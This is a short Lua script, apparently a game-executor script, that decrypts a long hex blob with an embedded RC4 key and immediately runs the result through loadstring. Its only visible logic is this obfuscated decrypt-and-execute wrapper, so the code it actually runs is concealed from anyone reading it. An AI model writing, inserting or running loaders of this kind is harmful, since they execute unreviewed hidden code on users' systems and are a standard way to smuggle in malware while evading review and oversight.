--[[ ⚓ El Capitan on top ]]
local k="678aac0082fe9499d83b8763e56c6aae46753b5ed1fca9060a76598f185231cf"
local d="f8652bec8eff1970ca595eb4f9f72532aaf61119e60f452b960c570f1dca0c39d24ed25b643923347f21af2e0d5d78c7a89d3c70156fb87a2f4f34d0ef988b9d04a953bdeca10934c5530d4380878773328a905f3f7805de694df3cbfd3642f5b40722bf326b7f4fce633a1e05c5febe831ad3c55b8e67240f86039f2521a67818c65bcd76addc7bff9b1b50d792029468d1e14e5e1bdb1de57f5d55bad3c9b1bbdb20fa3b36b1dc6e9623a292498e10718a73dc2cceda36e9bc3eb4a3369ea80e7cd18a00b8fffd728b94b33afb663f2bcf35433987fb68fd9ab768bd12d2e2f01b1dd1c40c71b6336bb0e88e2f9963092795d0d1baa438f954e5951589a6372e1e46486f6fa8d8eacc243c8518d7fc3ae53a9d2e78f223da1382c05f3e878ad66d4a7d22a513d5a26799e312b4a5eda7c5131aa2f47b04e4e05d8cce842df0045a594b76e70d750f2ea1e6799d606700397b2ca03cefd81ea03876e3ddb482a87ef0c66caed8eca3b77d9192b48450ba6b7a1f4cbd961c65afb7665927f2c49f2a1a374347aefaf87d0ca4a29f220334"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
